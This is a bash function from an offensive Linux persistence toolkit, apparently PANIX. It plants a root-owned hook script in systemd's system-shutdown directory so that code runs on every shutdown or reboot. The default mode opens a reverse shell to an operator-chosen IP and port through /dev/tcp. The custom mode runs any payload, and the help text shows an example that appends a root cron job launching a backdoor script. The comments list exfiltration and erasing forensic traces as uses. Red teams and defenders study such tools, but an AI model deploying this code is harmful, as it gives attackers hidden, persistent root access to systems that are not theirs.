setup_systemd_shutdown() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# systemd-shutdown hook persistence.
	#
	# Drops a script into /usr/lib/systemd/system-shutdown/ (or
	# /lib/systemd/system-shutdown/). systemd executes all scripts in
	# this directory during system shutdown/reboot, receiving one argument:
	# "halt", "poweroff", "reboot", or "kexec".
	#
	# This is useful for:
	#   - Last-chance data exfiltration before shutdown
	#   - Planting persistence artifacts that only exist briefly
	#   - Modifying boot config just before reboot
	#   - Cleanup of forensic traces
	#
	# The payload runs late in the shutdown sequence, after most services
	# have stopped but before filesystems are unmounted.
	#
	# Root only: requires write access to system-shutdown directory
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_systemd_shutdown() {
		echo "Usage: ./panix.sh --systemd-shutdown [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --systemd-shutdown --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom (plant cron job at shutdown for post-reboot persistence):"
				echo "sudo ./panix.sh --systemd-shutdown --custom --payload 'echo \"* * * * * root /tmp/backdoor.sh\" >> /etc/cron.d/panix'"
				exit 0
				;;
			--help|-h )
				usage_systemd_shutdown
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-shutdown: $1"
				echo "Try './panix.sh --systemd-shutdown --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --systemd-shutdown requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-shutdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Find system-shutdown directory
	local shutdown_dir=""
	for candidate in /usr/lib/systemd/system-shutdown /lib/systemd/system-shutdown; do
		if [[ -d "$candidate" ]]; then
			shutdown_dir="$candidate"
			break
		fi
	done

	# ================================================================
	# Locate system-shutdown directory
	# ================================================================
	if [[ -z "$shutdown_dir" ]]; then
		# Create it if systemd is present
		if [[ -d /usr/lib/systemd ]]; then
			shutdown_dir="/usr/lib/systemd/system-shutdown"
		elif [[ -d /lib/systemd ]]; then
			shutdown_dir="/lib/systemd/system-shutdown"
		else
			echo "[-] systemd not found. Cannot install shutdown hook."
			exit 1
		fi
		mkdir -p "$shutdown_dir"
		echo "[*] Created: $shutdown_dir"
	fi

	echo "[*] Using shutdown directory: $shutdown_dir"

	# Create shutdown hook script
	local hook_script="${shutdown_dir}/panix-shutdown.sh"

	if [[ $default -eq 1 ]]; then
		cat > "$hook_script" << HOOK_EOF
#!/bin/bash
# PANIX systemd shutdown hook
# Receives argument: halt|poweroff|reboot|kexec

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Fire reverse shell (best-effort, network may be going down)
nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &

# Give the connection a moment to establish
sleep 2

exit 0
HOOK_EOF
	else
		cat > "$hook_script" << HOOK_EOF
#!/bin/bash
# PANIX systemd shutdown hook
# Receives argument: halt|poweroff|reboot|kexec

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}

exit 0
HOOK_EOF
	fi

	chmod 0755 "$hook_script"
	chown root:root "$hook_script"
	echo "[+] Created shutdown hook: $hook_script"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd-shutdown hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
		echo ""
		echo "[!] NOTE: Network may be partially down during shutdown."
		echo "[!] Reverse shell is best-effort. For reliable shutdown persistence,"
		echo "[!] use --custom to plant artifacts (e.g., cron jobs, profile hooks)"
		echo "[!] that activate after the next boot."
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: System shutdown/reboot/halt."
	echo "[*] The hook runs LATE in the shutdown sequence."
	echo "[*] Survives reboots: yes (the hook script persists)."
	echo ""
	echo "[*] To test: sudo reboot (with listener ready)"
}
